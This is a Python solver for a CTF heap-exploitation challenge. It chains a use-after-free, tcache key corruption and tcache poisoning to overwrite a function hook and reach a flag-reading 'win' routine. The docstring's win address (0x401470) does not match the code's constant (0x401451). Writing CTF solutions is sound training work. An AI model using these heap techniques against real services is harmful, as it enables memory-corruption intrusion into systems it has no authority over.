#!/usr/bin/env python3
"""Solver for Da Nang CTF 2026 - Pwn Challenge 5.

Bug chain:
- clear() frees a slot buffer but leaves the slot metadata live.
- write() can still write to the freed buffer, so we can corrupt the tcache key.
- corrupting the key bypasses glibc's tcache double-free check.
- tcache poisoning returns a chunk overlapping the global slot table.
- overwrite slot0's emit hook with the win function at 0x401470.
"""
import argparse
import socket
import struct
import time

PROMPT = b"prompt-cache> "
SLOT0_META = 0x404040          # struct slot0: { hook, buf, size }
WIN = 0x401451                 # entry point of bounty gate (reads getenv("FLAG"))

p64 = lambda x: struct.pack("<Q", x)
u64 = lambda b: struct.unpack("<Q", b.ljust(8, b"\0")[:8])[0]


def recv_until(sock: socket.socket, marker: bytes = PROMPT, timeout: float = 1.0) -> bytes:
    end = time.time() + timeout
    data = b""
    sock.settimeout(0.03)
    while time.time() < end:
        try:
            chunk = sock.recv(4096)
            if not chunk:
                break
            data += chunk
            if marker in data:
                break
        except socket.timeout:
            pass
    return data


class Client:
    def __init__(self, host: str, port: int) -> None:
        self.sock = socket.create_connection((host, port), timeout=5)
        self.sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        recv_until(self.sock, timeout=1.0)

    def cmd(self, line: str | bytes, payload: bytes | None = None, timeout: float = 1.0) -> bytes:
        if isinstance(line, str):
            line = line.encode()
        self.sock.sendall(line + b"\n")
        if payload is not None:
            # The service reads exactly n raw bytes, then returns to the prompt.
            # A trailing newline is harmless and keeps the command parser aligned.
            self.sock.sendall(payload + b"\n")
        return recv_until(self.sock, timeout=timeout)

    def close(self) -> None:
        self.sock.close()


def extract_print(out: bytes) -> bytes:
    marker = b"::: "
    i = out.find(marker)
    if i < 0:
        return b""
    j = out.rfind(PROMPT)
    if j < 0:
        j = len(out)
    data = out[i + len(marker):j]
    return data[:-1] if data.endswith(b"\n") else data


def parse_args():
    parser = argparse.ArgumentParser()
    parser.add_argument('--remote', metavar='HOST:PORT', default='172.31.102.101:10065', help='challenge endpoint')
    parser.add_argument('--url', help='accepted for workflow compatibility')
    return parser.parse_args()


def main() -> None:
    options = parse_args()
    host, port = options.remote.rsplit(':', 1)
    c = Client(host, int(port))
    try:
        # 1) Create six adjacent 0x30 chunks.
        for i in range(6):
            c.cmd(f"alloc {i} 32")
            c.cmd(f"write {i} 32", bytes([0x41 + i]) * 32)

        # 2) Leak heap layout from freed tcache fd: free slot1, then slot3.
        c.cmd("clear 1")
        c.cmd("clear 3")
        leak = extract_print(c.cmd("print 3"))
        slot1_buf = u64(leak[:8])
        slot0_buf = slot1_buf - 0x30
        slot2_buf = slot0_buf + 0x60

        # 3) Use slot5 for tcache dup. Corrupt key, then free it again.
        c.cmd("clear 5")
        c.cmd("write 5 16", b"K" * 16)
        c.cmd("clear 5")

        # 4) Poison tcache fd so the second malloc returns global slot0 metadata.
        c.cmd("write 5 16", p64(SLOT0_META) + p64(0))
        c.cmd("alloc 6 32")
        c.cmd("alloc 7 32")

        # 5) Overwrite slot0 = { hook, buf, size } and trigger print 0.
        c.cmd("write 7 32", p64(WIN) + p64(slot2_buf) + p64(32) + p64(0))
        out = c.cmd("print 0", timeout=2.0)
        print(out.decode("latin-1", errors="replace"), end="")
    finally:
        c.close()


if __name__ == "__main__":
    main()
